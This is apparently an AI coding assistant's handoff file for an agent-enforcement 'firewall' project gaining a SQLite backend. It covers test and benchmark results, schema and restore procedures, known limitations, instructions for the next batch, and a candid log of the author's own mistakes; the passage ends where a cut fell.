- Reproductions: Batch 1 0/6 on both backends; Batch 2.1 0/6 (6/6 on Batch 2).
- Restart evidence identical to Batch 2's.
- Repeated suites: multi-process 6/6, `kill -9` crash 10/10, rollback multi-process 6/6, deterministic 5/5, rollback 3/3, migrations **4/5** (one failure: pre-existing D-5, see 2.1-F), transactions 3/3, persistence 3/3.
- Mutation checks: Batch 1 10/10; SQLite **30/30 caught** (S1-S30, none survived), plus a deterministic-only pass catching S1, S3, S7 and S29.
- External-payment harness (D-2): **32/32 as before** (no automatic double charge; a wrong human FAILED resolution still double-charges, as documented).
- Benchmarks (`bench:sqlite`, two runs in reverse order, idle machine): file database `synchronous=FULL` full-path refund **389 -> 219/s**, read 443 -> 186/s; `NORMAL` refund 779 -> 221/s; 4 processes FULL 351 -> 176/s. The anchor is always written with FULL, and each write adds anchor I/O. In-memory and `:memory:` SQLite unchanged. The 50 ms decision-path target is still met in this sandbox (p99 <= 21 ms).

### 2.1-F Mistakes and corrections during Batch 2.1 (honesty log)
- **A race in my own new code, found by the first verification battery.**
  - What failed: one full run had a Batch 2 multi-process test fail on the losers' refusal code (the invariant, exactly one execution, held), and 2 of 5 `kill -9` crash-suite runs failed.
  - The defect: the unlocked freshness read could see the database before, and the anchor after, a concurrent commit on the same file. That produced a false `ROLLBACK`, a spurious fail-closed refusal.
  - Fix and proof: the consistent-view read, a deterministic regression test (fails on the old logic, passes on the fix) and mutant S30.
  - What I could not prove: I could not reproduce the two original failures on demand with the old code (20 token-race rounds, 6 crash runs). The first battery did not keep the crash logs, which was my mistake, so their cause is plausible but not proven.
  - After the fix: 0 failures in 33 crash-suite runs (8 + 15 + 10) and 6/6 multi-process runs.
- **A pre-existing intermittent failure surfaced (D-5, NOT fixed, documented).**
  - What happened: in 1 of 5 runs of `migrations.test.ts` in the final battery, one of six processes creating the same brand-new database at the same instant failed with `database is locked` at `PRAGMA journal_mode=WAL` (Batch 2 `Db` constructor, unchanged).
  - Why it hung: the Batch 2 test helper then left the other workers waiting forever, which hung the run.
  - Conditions: it occurred while orphaned workers that I had left running were busy-waiting. Not reproduced in 32 later runs (16 on the Batch 2 code, 16 on this tree, idle and under 4-core synthetic load).
  - Impact and recommended fix: fail closed (the process cannot open; no data impact). Retry the WAL switch with backoff, and make the multi-process test helper kill its workers on failure.
- **Orphaned processes (my mistake).** Stopping the first battery left child workers busy-waiting, and a later mutant hang left more. They distorted one benchmark run, which I discarded and re-measured on an idle machine. The mutation script now records a hang per mutant and kills that mutant's leftover workers.
- **Test-authoring mistakes (fixed in my new tests only):** a helper returned no backend; a multi-process test mixed the fake test clock with real-clock workers (sessions had expired); two assertions expected the wrong outcome shape (`DENIED` where the gateway correctly returns `PENDING_APPROVAL` with `APPROVAL_REUSED`).
- **Repro script:** R2 initially reused a file that R1 had already modified; fixed before the baseline was recorded.
- **D-3 rule scope:** the CLI used to reject keys merely *starting* with words such as "test"/"secret"/"aif". The unified rule rejects keys made only of such words and known placeholder phrases anywhere, but accepts `test-signing-key-0123456789abcdef` (needed by every existing test) and `'k'.repeat(32)` (an existing test). It cannot measure entropy.

### 2.1-G Remaining limitations (in addition to section 13)
- **The anchor is not tamper-proof.** Its directory must be protected and never restored together with the database. Single host only.
- **Every write costs more anchor I/O** (benchmark in the report).
- ~~Frozen-migration test pins `[1, 2, 3]`~~ **Resolved at the closure:** migration 4 added with authorization (section 2.2-C/D).
- **D-2 is unchanged.** AIF cannot guarantee exactly-once external payments.
- ~~D-5 (pre-existing): concurrent first open fails at the WAL switch~~ **Fixed at the closure** (section 2.2-B).
- **Performance.** Rollback protection costs about 2x throughput on file databases with FULL and about 3.5x with NORMAL (see 2.1-E). Options for later: anchor sync following the database's sync mode (fail-closed-safe after power loss), and fewer unlocked freshness reads per request.

---------------------------------------------------------------------------------------------------

## 1. Completed work (Batch 2)

| # | Requirement | Status | Evidence |
|---|---|---|---|
| 1 | Storage ports for the existing stores; keep in-memory implementations; add SQLite; keep the Firewall public API where possible | **Done** | `src/ports.ts`, `src/backend.ts`, `src/sqlite/*`. The 68 pre-existing tests pass unmodified on memory (68/68) and on SQLite (67/67; one in-memory-only tamper test is skipped, its SQL-level equivalents are in `persistence.test.ts`). API changes: section 12 |
| 2 | Persist approvals + consumption, token usage/replay protection, spend reservations + transaction state, agent identity + execution state, audit + incident logs, idempotency keys | **Done** | schema (section 6); `persistence.test.ts` restart tests; `repro/RESULTS-batch2-restart.txt` (memory forgets everything, SQLite keeps everything) |
| 3 | Transactions, atomic compare-and-set, cross-process protection, uniqueness constraints, safe financial reservations, parameterized queries, safe failure handling | **Done (one host)** | `multiprocess.test.ts` (8 real processes), `transactions.test.ts` (failure injection), `stores.test.ts` (constraints, hostile strings, differential test vs the in-memory ledger), `crash.test.ts` (`kill -9`) |
| 4 | Versioned migrations; restart / interrupted-transaction / recovery tests; backup/restore and the experimental status of `node:sqlite` documented | **Done** | `migrations.test.ts`, `crash.test.ts`, `persistence.test.ts` (backup, restore, lockdown); README "Batch 2" section; sections 7-8 below |
| 5 | Preserve original + Batch 1 tests; add SQLite tests incl. real multi-process concurrency; type-check; benchmarks | **Done** | section 9 (127/127; tsc exit 0; sha256 identical), section 11 |

**What "Done" does NOT mean** (details in section 13):
- One host, local disk only. No replication, no network filesystems, no PostgreSQL.
- Process-crash safety is tested (`kill -9`). **Power-loss durability is not tested** (it cannot be in this sandbox).
- `node:sqlite` is **experimental** in Node 22; its API may change in a Node release.
- Rate-limit windows, loop windows, circuit-breaker violation counters and behavioral baselines are still per process (the *suspension* a breaker causes is persisted).
- No HTTP API, no admin authentication over HTTP, no dashboard, no real integrations. The `src/cli.ts` tool is local operations only (migrate / verify / backup / lockdown).

## 2. Incomplete / not started (do not assume any of this exists)

- HTTP API, administrator authentication, rate limiting at an HTTP edge -> **Batch 3** (instructions in section 15).
- Dashboard (Phase 4 UI) -> a later batch. Real integrations (GoHighLevel, n8n, Make, MCP, Slack, Teams, email, payment gateways): none; only `SimulatedAdapter` / `UnconfiguredAdapter`; the notifier reports `delivered:false`.
- PostgreSQL / multi-host operation / replication / failover. SQLite is single-host by design.
- Persistence of rate-limit, loop-detection, breaker-violation and baseline state. Retention policies for audit, approvals, sessions, incidents, spend and idempotency rows: **nothing but finished execution records is ever deleted** (finished ledger records are pruned after 24 h), so the database grows without bound.
- Signing-key rotation, encryption at rest, KMS/HSM, asymmetric signatures, an external anchor for the audit head.
- Everything under "Not built" in `README.md`.

## 3. What happened to the working tree during this session (read this)

The sandbox was reset while the Batch 2 documentation was being written: the whole working tree (`/home/claude/aif-b2`) disappeared. Only the three earlier zips in the outputs folder survived. The tree was **rebuilt, not rewritten**: `aif-enforcement-core-batch1.zip` was extracted and the recorded shell commands that had built Batch 2 were replayed in their original order from the session transcript (35 commands; four purely diagnostic ones were skipped; every file edit asserts its expected old text and the driver stopped on any error marker, so a divergence would have stopped the replay; none did). The rebuilt tree was then verified from scratch, and **every result in this document comes from that rebuilt tree on Node v22.23.4** (the earlier runs used 22.22.2). The restart-evidence script produced output identical to what was recorded before the reset. If you doubt the rebuild, run section 15 step 1 and the section 9 commands yourself.

## 4. Files changed vs Batch 1 (`aif-enforcement-core-batch1.zip`)

Modified (+added/-removed lines):
- `src/gateway.ts` (+131/-94): backend-based; `claim()`, `commitSync()` and credential re-verification in `execute()` run inside `backend.tx()`; async work (impact lookup) before the transaction, notifier after; `close()`; `staleExecutionMs`; `Backend.readOnly` skips startup recovery.
- `src/approvals.ts` (+39/-21): decision/check logic split out so any store can use it (`applyDecision`, `checkApproval`); `consume(id, orgId?)` is an org-scoped compare-and-set.
- `src/registry.ts` (+44/-20): builders and mutators exported so the SQLite directory shares the exact same validation.
- `src/containment.ts` (+33/-13): `MemorySpendIdem` (spend + idempotency behind `SpendIdemPort`); `Containment` takes the port.
- `src/executions.ts` (+8/-1): implements `LedgerPort`; `startedAt` is set whenever a record enters EXECUTING.
- `src/types.ts` (+4): `Incident`. `src/index.ts` (+3/-1): exports `createMemoryBackend`, `setDefaultBackend`, port types. `package.json` (+11/-3): scripts. `repro/mutation-check.py` (+1/-1).

New:
- Core: `src/ports.ts`, `src/backend.ts`, `src/config.ts` (signing-key loading), `src/cli.ts` (operations CLI).
- SQLite: `src/sqlite/db.ts` (connection, `tx()`), `src/sqlite/migrations.ts`, `src/sqlite/stores.ts` (all seven stores), `src/sqlite/index.ts` (`openSqliteBackend`, `backupDatabase`, `verifyDatabase`, `postRestoreLockdown`).
- Tests: `test/sqlite/{migrations,stores,persistence,transactions,crash,multiprocess}.test.ts` (59 tests), `test/sqlite/mp.ts` (multi-process harness), `test/workers/worker.ts` (child-process worker), `test/support/sqlite-default.ts` (preload that runs the existing suites on SQLite).
- Evidence/tools: `repro/batch2-repro.ts`, `repro/RESULTS-batch2-restart.txt`, `repro/mutation-check-sqlite.py`, `bench/bench-sqlite.ts`.

Untouched, byte-identical (sha256 in section 16): `test/enforcement.test.ts`, `test/advanced.test.ts`, `test/helpers.ts`, `test/concurrency.test.ts`, `test/executions.test.ts`.

## 5. Architecture and security decisions

1. **Ports.** The Firewall depends only on `Backend` (`registry`, `policies`, `approvals`, `audit`, `ledger`, `spend`, `incidents`, `tx`, `close`). `createMemoryBackend` is the default; `openSqliteBackend` is opt-in; `setDefaultBackend` changes the process default (used by the test preload). `src/index.ts` never imports `node:sqlite`.
2. **One atomic unit per security decision.** `claim()` (approval consume, idempotency key, spend reservation, ledger insert, audit) is synchronous and runs inside `backend.tx()`. SQLite: `BEGIN IMMEDIATE` at the outermost level (write lock taken up front, so racing processes queue), `SAVEPOINT` when nested, `ROLLBACK` on any exception. No transaction ever spans an `await`.
3. **Compare-and-set decides every race**, in one statement: approval `UPDATE approvals SET status='CONSUMED' WHERE id=? AND org_id=? AND status='APPROVED'`; token `UPDATE executions SET state='EXECUTING', started_at=? WHERE id=? AND state='PENDING' AND expires_at>?`; spend `UPDATE spend SET micro = micro + ? WHERE agent_id=? AND day=? AND micro + ? <= ?`; idempotency `PRIMARY KEY (org_id, agent_id, key)`; one PENDING approval per request via a partial unique index. A changed-row count of 1 is the only winner.
4. **Security state is re-read, not cached.** Agent status/epoch, kill switch, taint, approvals, spend and the ledger are read from the database inside each transaction, so a revocation, kill switch or taint written by another process is seen immediately (tested across processes). The only cache is the parsed current policy (`SqlitePolicies`), and every read first compares the database's head hash with the cached one, so a publish by another process invalidates it (tested: a process that cached version N sees N+5 after five other processes publish; mutant S14 breaks it and is caught). `execute()` re-verifies credentials inside the token transaction.
5. **Fail closed.** A closed database, a read-only database and lock contention beyond `busy_timeout` (5 s) produce a refusal, never an allow, and never leave a half-open transaction (tested). An injected failure at any step of a claim (the decision audit entry, the idempotency record, the spend reservation, opening the ledger record) rolls back the whole claim: approval still unconsumed, key unrecorded, spend unreserved, nothing executed (tested at each of the four points). Administrative changes (kill switch, suspension, policy publish) and their audit entries are one unit: if the audit write fails the change is undone.
6. **Outcome-recording failure is UNKNOWN, not failure.** If the payment ran and recording the result fails (disk full, database unavailable), the result is withheld, the token stays spent, and recovery marks the execution UNKNOWN. Spend and idempotency key stay reserved, identical operations stay blocked.
7. **Crash recovery.** At startup (unless read-only) executions left EXECUTING longer than `staleExecutionMs` (default 2 x `adapterTimeoutMs` + 5 s) become UNKNOWN; unused authorizations expire and release their reservation. **All processes sharing a database must use the same `adapterTimeoutMs`/`staleExecutionMs`**, otherwise one process may mark another's slow-but-live execution UNKNOWN (safe, but it blocks retries until an administrator or a late result settles it).
8. **Money is stored as integer micro-units** so repeated reserve/release cannot drift.
9. **Audit.** Per-org HMAC-signed hash chain, `PRIMARY KEY (org_id, seq)`, appended in the same transaction as the decision; triggers abort UPDATE/DELETE. Policy history is a second chain, immutable by trigger. A privileged attacker who drops the triggers and edits, deletes or recomputes rows is still detected by `verify` (no key, no valid signatures; tested). **Tail truncation is not detectable** without an external anchor of `audit.head()`.
10. **Restore is dangerous; `postRestoreLockdown` is mandatory** after restoring an older backup (section 8).
11. **Secrets.** The signing key is never stored in the database. `loadSigningKey` prefers `AIF_SIGNING_KEY_FILE` (must not be group/world readable), requires >= 32 characters and rejects placeholders. Agent API keys are stored as hashes only. The database file is created `0600`; a file that is not a SQLite database is refused and left untouched; a different signing key cannot validate the chain, approvals or tokens (tested).
12. **SQL.** Every data value is a bound parameter (hostile strings in every lookup are inert; tested). The only SQL text built dynamically uses internal constants: four fixed table names (a TypeScript literal union), fixed predicate fragments with `?` placeholders in the audit query, a savepoint counter and sanitized pragma values. `STRICT` tables, CHECK constraints, composite foreign keys that include `org_id`.

## 6. Schema decisions (`src/sqlite/migrations.ts`, migrations 1-3, frozen)

| Migration | Tables | Notes |
|---|---|---|
| 1 core directory | `orgs`, `users`, `tools`, `agents`, `sessions` | `orgs.suspended` is the kill switch. Roles are CHECK-constrained. `UNIQUE (id, org_id)` on users/agents/sessions so children can use **composite foreign keys** `(agent_id, org_id) -> agents(id, org_id)`: a row of tenant B cannot point at tenant A's agent or session. Agent `status` in (active, suspended, revoked), `epoch` invalidates old tokens. Session `tainted`, `injection_suspected`, `taint_sources` |
| 2 governance | `policy_versions`, `approvals`, `audit`, `incidents` | `policy_versions` PK `(org_id, version)` + triggers: immutable. `approvals.status` in (PENDING, APPROVED, REJECTED, EXPIRED, REVOKED, CONSUMED); partial unique index `uq_approvals_pending(dedupe_key) WHERE status='PENDING'`; arguments stored as JSON; the round trip is tested bit-for-bit so the cryptographic binding still validates. `audit` PK `(org_id, seq)` + indexes on type, correlation id, ts + append-only triggers |
| 3 enforcement state | `idempotency`, `spend`, `executions`, `execution_events` | `idempotency` PK `(org_id, agent_id, key)`. `spend` PK `(agent_id, day)`, `micro INTEGER CHECK (micro >= 0)`. `executions.id` = the execution token's `jti` (one token = one record = the replay guard); state CHECK in (PENDING, EXECUTING, SUCCEEDED, FAILED, UNKNOWN); partial indexes for the in-flight duplicate lookup and for expiry/recovery scans. `execution_events` is the append-only state trail (UPDATE aborts; cascade-deleted only when its execution is pruned) |

Pragmas: `journal_mode=WAL`, `foreign_keys=ON`, `synchronous=FULL` (default; `NORMAL` selectable and NOT recommended for payments), `busy_timeout=5000`. Not stored in the schema: the signing key.

## 7. Migration instructions

- **Apply:** automatic when `openSqliteBackend` opens a writable handle; or `node src/cli.ts migrate`. Safe to run from several processes at once (whether a migration is already applied is decided inside the write transaction).
- **Add a schema change:** append `{ id: 4, name: '...', sql: '...' }` to `MIGRATIONS`. **Never edit a shipped migration**: its checksum (`sha256(id|name|sql)`) is recorded in `schema_migrations`; startup refuses an edited migration or a database that is newer than the software; `migrations.test.ts` freezes the three shipped checksums (section 16), so you must add the new one there deliberately. Each migration runs in its own transaction; a failing migration leaves nothing behind.
- **Before upgrading a deployment:** `node src/cli.ts backup --to <file>` then `verify` the backup, then start the new version.
- **Read-only handles** (`readOnly: true`) never migrate: they refuse an unmigrated or damaged database.
- There are **no down-migrations**. Roll back by restoring a backup and running the lockdown procedure (section 8), or fix forward.

## 8. Backup and restore

- **Backup (online, safe while serving):** `node src/cli.ts backup --to /backups/aif-DATE.db` uses SQLite's backup API, refuses to overwrite, writes mode 0600 and verifies the result (`integrity_check`, migration checksums, every org's audit and policy chain).
- **Verify any copy without modifying it:** `node src/cli.ts verify --db <file>` (exit code 2 on failure). The correct signing key is required; a wrong key makes the chain fail to verify.
- **Restore:** stop all AIF processes -> replace the database file and **delete leftover `-wal`/`-shm` files of the old database** -> `chmod 600` -> `verify` -> **`node src/cli.ts lockdown` if the backup is older than the database it replaces** -> reconcile downstream systems for the gap -> lift each org's kill switch.
- **Why the lockdown is mandatory:** the restored database has forgotten everything after the backup. Approvals consumed since then are `APPROVED` again (they could be executed twice), idempotency keys and spend are gone, executions are missing. `lockdown` turns on every org's kill switch, revokes open approvals, expires unused authorizations, marks interrupted executions UNKNOWN and writes an audit entry per org. Tested: without it a stale approval executes again; with it the hole is closed.
- Copy the backup off the host and keep an external record of `audit.head()` per org; tail truncation is otherwise undetectable.

## 9. Test commands and results (actual; rebuilt tree, Node v22.23.4, linux/x64)

```bash
npm install                 # dev-only: typescript, @types/node
npm test                    # 127 tests: memory suites + all SQLite suites
npm run test:sqlite         # the 4 original+Batch 1 suites on SQLite, unmodified (preload)
npm run test:all
npx tsc --noEmit
node repro/batch1-repro.ts .                                                # memory
node --import ./test/support/sqlite-default.ts repro/batch1-repro.ts .      # SQLite
node --no-warnings repro/batch2-repro.ts                                    # restart evidence
python3 repro/mutation-check.py            # Batch 1 mutants (memory)
python3 repro/mutation-check-sqlite.py     # Batch 2 mutants (SQLite)
npm run bench:sqlite ; npm run bench
```

| Check | Result |
|---|---|
| `npm test` (3 runs, 39-42 s each) | **127 tests, 127 pass, 0 fail, 0 cancelled**, every run |
| `npm run test:sqlite` (2 runs) | **67 tests, 67 pass** (68 minus the skipped in-memory-only tamper test) |
| per suite | enforcement 29, advanced 10, concurrency 19, executions 10 (= 68 pre-existing); migrations 6, stores 13, persistence 15, transactions 10, crash 5, multiprocess 10 (= 59 new) |
| `npx tsc --noEmit` | **exit 0**, no errors (strict, `erasableSyntaxOnly`), also after the mutation runs |
| original + Batch 1 test files | **sha256 identical** (`sha256sum -c`, section 16) |
| `kill -9` crash suite, repeated | **12/12 runs fully green** |
| multi-process suite, repeated | **5/5 runs fully green** |
| migration race (6 processes, fresh DB), repeated | **10/10 runs green** |
| Batch 1 reproductions | **0 of 6 show the flaw**, on memory AND on SQLite |
| restart evidence | memory after restart: agent unknown, taint lost, approval GONE, audit 1 (was 22), ledger 0, spend 0, the retry is only refused because the agent itself no longer exists (UNAUTHENTICATED), i.e. no duplicate check survives; used token -> TOKEN_UNKNOWN. SQLite: agent known, taint kept, approval APPROVED, audit 25 (was 22), ledger 3, spend 60, retry -> DUPLICATE_OPERATION, used token -> TOKEN_REPLAYED |
| mutation check, Batch 1 (10 mutants) | **10 caught, none survived** |
| mutation check, Batch 2 (14 mutants S1-S14, ~50 s) | **14 caught, none survived** |

Multi-process tests (`test/sqlite/multiprocess.test.ts`, 8 child processes on one database file, started behind a barrier): one approval -> exactly one execution; one execution token -> exactly one; one idempotency key (identical or conflicting copies) -> exactly one; daily limit 100 -> reservations never exceed it; same operation under different keys while it runs -> one; concurrent approvers -> one decision; six concurrent audit writers -> no gap, no fork, chain verifies; revocation / kill switch / taint written by one process enforced by another; five processes publishing policies -> contiguous versions, intact chain.
Crash tests (`kill -9`): mid-payment -> next process finds UNKNOWN, spend kept, retries refused, administrator can settle; inside an open transaction -> nothing survives and the write lock is released; after commits -> every committed audit entry durable and chain intact; between authorize and execute -> authorization still good exactly once, an unused one expires and releases its spend; workers killed at random during a payment stream -> every committed claim has its audit entry, ledger row and reservation; at most one abandoned authorization per killed worker, and those expire.
Failure injection (`transactions.test.ts`): a write failing mid-transaction leaves the approval unconsumed, the key unrecorded and the spend unreserved; outcome-recording failure -> UNKNOWN; lock contention, closed and read-only databases fail closed; a suspension committed by another process between `execute()`'s pre-check and token consumption is still caught.

## 10. Mutation testing, what it covers

`repro/mutation-check-sqlite.py` breaks one fix at a time in a temporary copy and requires the suite to fail: S1 approval consume ignores the APPROVED status; S2 ledger begin no longer requires PENDING; S3 deferred instead of immediate transactions; S4 spend reserve ignores the limit; S5 commit not in a transaction; S6 idempotency keys overwritten; S7 audit append not a transaction; S8 interrupted executions recovered as FAILED; S9 no credential re-check in the token transaction; S10 migration runner not re-checking under the lock; S11 audit trigger removed; S12 startup recovery never runs; S13 lockdown does not revoke approvals; S14 the policy cache is trusted without checking the database head (a policy published by another process would not be seen). All caught. It does not prove the absence of other defects.

## 11. Benchmarks (actual; `npm run bench:sqlite`; Node 22.23.4; single process unless stated)

The database file lives in `/tmp` on a cloud sandbox VM: **fsync cost here is not representative of production storage.** The adapter is an in-process simulation. Latencies in ms.

| Backend | authorize only (read) p50 / p95 / p99 | full path read p50 / p95 / p99 | full path refund p50 / p95 / p99 | refund throughput |
|---|---|---|---|---|
| memory (n=10000) | 0.078 / 0.156 / 0.479 | 0.112 / 0.246 / 0.425 | 0.133 / 0.248 / 0.519 | 5,864/s |
| SQLite `:memory:` (n=5000) | 0.267 / 0.574 / 0.900 | 0.533 / 1.041 / 1.953 | 0.607 / 1.029 / 1.964 | 1,457/s |
| SQLite file, NORMAL (n=1500) | 0.277 / 0.574 / 12.272 | 0.599 / 1.489 / 13.082 | 0.748 / 2.045 / 15.281 | 745/s |
| SQLite file, FULL (n=400) | 0.844 / 1.261 / 2.312 | 1.755 / 3.499 / 4.812 | 2.009 / 3.321 / 4.745 | 461/s |

Concurrent processes on one file (each process 100 full-path reads): NORMAL 738 / 677 / 694 calls/s for 1 / 2 / 4 processes; FULL 465 / 346 / 350. Writers are serialized, so more processes add contention, not throughput. An earlier run of the same benchmark on the same VM measured FULL = 233 / 266 / 260 calls/s: expect up to ~2x run-to-run variation. NORMAL showed a 12-15 ms p99 tail in both runs (cause not investigated).
Reading: durable decisions cost about 13x the throughput of memory with `synchronous=FULL` here; the 50 ms decision-path target is still met in this sandbox, but re-measure on the production disk. `NORMAL` can lose recently committed transactions on power loss (not on process crash) and is not recommended where a lost idempotency key or reservation means a duplicate payment. In-memory benchmark (`npm run bench`, 20,000 calls): authorize-only read p50 0.076 ms; full path p50 0.163 ms, ~4.8k/s.

## 12. Public API changes

- **Added:** `FirewallOptions.backend`, `FirewallOptions.staleExecutionMs`, `Firewall.close()`; exports `createMemoryBackend`, `setDefaultBackend` and the port types from `src/index.ts`; from `src/sqlite/index.ts`: `openSqliteBackend`, `sqliteMemoryFactory`, `backupDatabase`, `verifyDatabase`, `postRestoreLockdown`, `migrate`, `checkSchema`, `MIGRATIONS`, `LATEST`, `Db`.
- **Changed (type level):** `Firewall.registry / policies / audit / approvals / executions` are typed as ports (`DirectoryPort`, `PolicyPort`, `AuditPort`, `ApprovalPort`, `LedgerPort`), not the concrete in-memory classes; the in-memory classes implement them. `ApprovalStore.consume(id, orgId?)`. `Containment` takes a `SpendIdemPort` as an optional third argument.
- **Behavior:** the `Firewall` constructor runs startup recovery (a write) unless `backend.readOnly`. A read-only Firewall can verify audit, provenance and scorecards but every enforcement call fails closed. In memory mode `tx()` just runs the function (atomic with respect to the event loop, **no rollback**).
- **Pitfall:** with SQLite, records returned by `registry.agents.get(id)` etc. are **copies**. Mutating them (`agent.status = 'suspended'`) works in memory but silently does nothing on SQLite. Always use the mutators (`setAgentStatus`, `setOrgSuspended`, `taintSession`, `rotateKey`, ...). Batch 3 code must not rely on object identity.

## 13. Known limitations (read before relying on this)

1. **One host.** SQLite file locking is unreliable on NFS/SMB; no replication, no failover, no multi-host. Processes must share a local filesystem.
2. **Power-loss durability untested.** `kill -9` does not discard the OS page cache. Durability under power loss rests on SQLite's `synchronous=FULL` guarantee, which this project could not test.
3. **`node:sqlite` is experimental in Node 22** (ExperimentalWarning on stderr). A Node upgrade can change or remove behavior: re-run `npm run test:all` after every upgrade; pin the version in deployment.
4. **Writers are serialized**; throughput is bounded by commit latency (section 11). A lock wait over 5 s fails the request closed.
5. **Per-process state remains:** rate limits (N processes allow about N x the rate), loop windows, breaker violation counters (the resulting suspension is persisted), behavioral baselines, registered adapters, notifier.
6. **Unbounded growth.** Only finished execution records are pruned (24 h). Audit, approvals, sessions, incidents, spend and idempotency rows are kept forever (idempotency keys must be, by design).
7. **Audit tail truncation is undetectable** without an external anchor; a holder of both the signing key and write access to the file can forge history; the signing key is a single HMAC key with no rotation.
8. **No encryption at rest**; the database contains tool arguments (they may hold personal data) and approval metadata. File mode 0600 is the only protection.
9. **Downstream dedup is not ours.** After UNKNOWN the money may or may not have moved; an adapter must forward `executionId`/`idempotencyKey`, and an administrator must reconcile (`resolveExecution`). A restore requires reconciliation for the gap.
10. `staleExecutionMs` must be consistent across processes (section 5 item 7). A restarted process marks other processes' long-running executions UNKNOWN if they exceed it.
11. The differential test (random operations, memory vs SQLite ledger) shows agreement on the ledger only; other stores are covered by unit, restart and multi-process tests, not by a model-based test.
12. All pre-existing limitations in `README.md` and Appendix A still apply (heuristic injection detection, syntactic SSRF guard, DLP patterns, single HMAC key, ...).

## 14. Mistakes and corrections during Batch 2 (honesty log)

- **Migration runner race** (found by a probe, then fixed): six processes starting on a fresh file at once failed with "table ... already exists" in 16-18 of 25 rounds (two runs). Cause: "is it applied?" was decided outside the write lock. Fix: decide inside the transaction. After the fix 0 of 25 rounds failed; the in-tree test (six processes) passed 10/10 repeated runs.
- **`startedAt` was not set when a record entered EXECUTING** in either ledger (found by the differential store tests); a record without a start time could never be recovered. Fixed in both.
- **A read-only Firewall threw in its constructor** (startup recovery writes). Fixed with `Backend.readOnly`.
- **The kill -9 stress test assumed a worker could not die between authorize and execute.** It can, leaving one valid PENDING authorization, so the test failed intermittently ("unrecovered"). The assumption was wrong, not the code: the test now allows at most one abandoned authorization per killed worker, requires none to be left EXECUTING, and additionally asserts that they expire and their reservations are released. 12/12 repeated runs green (twice: before and after the rebuild).
- **A claim I wrote in this document was not actually tested** (found while checking the text against the code): that a policy published by another process invalidates a process's cached policy. The existing five-publisher test never read `current()` again. I added that assertion to `multiprocess.test.ts` and mutant S14; with the stale-cache mutant the test fails, without it 5/5 repeated runs pass. Lesson: re-check every sentence of the handoff against a test.
- **Test-authoring mistakes**, all fixed in tests: a STRICT-table expectation, a union-type compile error, scenario ordering/limit errors in `repro/batch2-repro.ts`.
- **The sandbox reset** (section 3): the tree was rebuilt by replaying the recorded commands and re-verified; I did not rewrite anything from memory.
- Earlier (Batch 1 hand-off): out-of-scope SQLite/HTTP work had been started before batches were defined; it was quarantined as `aif-wip-batch2-UNVERIFIED.zip` and **not merged**. Batch 2 was re-derived from the Batch 1 design.

## 15. Batch 3 — exact instructions (DONE in Batch 3; kept for the record. Where Batch 3 deviated: the owner's Batch 3 prompt required password login with Argon2id, so migration 5 and one runtime dependency were added with the owner's approval; see 3-A, 3-D)

**Goal:** expose the existing Firewall over HTTP with authenticated agent and administrative access, deny-by-default authorization, input validation and rate limiting, without weakening any Batch 1-2 guarantee.

1. **Start-state check (mandatory, show the real output):** exactly the checkpoint in section 2.2-H. If a number differs, stop and report it.
2. **Write a short design note first** (threat model of the HTTP edge: who calls, with which credential, what they can reach, what a stolen credential allows). Implement with `node:http` (no new runtime dependency). Bind to loopback by default; TLS terminates at a reverse proxy: document it, do not claim in-process TLS unless you implement and test it.
3. **Admin tokens.** The table already exists (migration 4, section 2.2-C). Implement issuing and verification against it: a 256-bit random token shown once; store only its hash (HMAC with the server key or SHA-256, lowercase hex); constant-time compare; expiry and revocation enforced in SQL (`revoked_at IS NULL AND expires_at > now`); record `last_used_at`. A CLI command bootstraps the first `SUPER_ADMIN` token (printed once, never logged). If the schema must change, append migration 5 (never edit 1-4) and ask the owner before changing the frozen-migration test.
4. **Authentication:** two credential classes. Agent API keys (already hashed in `agents`) for `sessions / authorize / execute`; admin tokens for everything else. The `org_id` always comes from the credential, **never** from the URL or body. Uniform error for unknown/expired/revoked/malformed credentials; throttle repeated failures.
5. **Authorization:** every route maps to a permission that already exists in the RBAC matrix (`src/registry.ts`); a route without an explicit mapping is denied. A cross-tenant id returns 404 (no enumeration). Generate the role x route test matrix from the same table.
6. **Endpoints, only for functions that exist:** sessions, authorize, execute, execution status (so a client with a timeout can *query* instead of retrying), approvals list/decision, policy publish/history/verify, agents register/suspend/revoke/rotate key, kill switch, audit query/verify/export, incidents, executions list/resolve, scorecard, provenance. Do not add endpoints for features that are not built.
7. **Input validation:** strict per-route schemas that reject unknown fields, `__proto__`/`constructor` keys, excessive depth and size (body limit), wrong content type; header and URL limits; request, header and idle timeouts; connection caps.
8. **Rate limiting at the edge:** token buckets per credential and per source address, plus failure throttling. Decide explicitly whether counters are per process (document the N-process multiplier, as for Batch 2 limits) or shared in SQLite (measure the cost). Keep the core's own rate limits.
9. **Timeout and disconnect semantics:** a client timeout or dropped connection must not cancel an execution and must not cause a second one. Repeating `execute` with the same token returns TOKEN_REPLAYED; the status endpoint reports the real state. If the response cannot be delivered, the ledger still holds the truth. Shutdown: stop accepting, drain in-flight requests, then `fw.close()`; a hard kill is covered by startup recovery.
10. **Errors:** no stack traces, SQL or internal ids in responses; correlation id in every response and audit entry; any internal exception returns 5xx with no side effect (fail closed). Database unavailable -> 503, not allow.
11. **Tests required (new, originals untouched):** authentication (missing, malformed, expired, revoked, wrong org); authorization matrix for every role x route; tenant isolation (org A credential against org B ids); validation fuzzing and oversize bodies; rate limiting and failure throttling; HTTP-level concurrency (parallel approve/execute/replay over real sockets from several processes -> one execution); persistence across a server restart; failure scenarios (database locked/closed, adapter timeout -> UNKNOWN visible through the status endpoint, client disconnect mid-execute); graceful shutdown and `kill -9` of the server mid-execute -> UNKNOWN after restart. Add mutation checks for the new security-critical code.
12. **Acceptance:** all tests green on both backends, `tsc` clean, reproductions 0/6, both mutation checks plus a new HTTP mutation check clean, benchmark of the HTTP path (memory and SQLite, FULL), HANDOFF.md updated with the same sections as this one, README updated (including an honest list of what the API does not protect against).
13. **Explicitly NOT in Batch 3:** dashboard, real adapters/notifiers (Slack, email, payment gateways, GoHighLevel, n8n, Make, MCP), PostgreSQL, multi-host. `aif-wip-batch2-UNVERIFIED.zip` contains an unreviewed HTTP/admin-token sketch (`src/http/*`, `src/bootstrap.ts`); read it as ideas only, do not merge it.

(For orientation only: Batch 4 = dashboard; Batch 5 = real adapters and notifiers; later = PostgreSQL / multi-host.)

## 16. How to resume in a fresh conversation

1. Upload `aif-enforcement-core-final.zip` (the next phase starts from it; check its sha256 against `SHA256SUMS-final.txt`). If you have your real AIF repository, upload that too: it has never been seen, and nothing here has been integrated with it.
2. Paste this prompt:

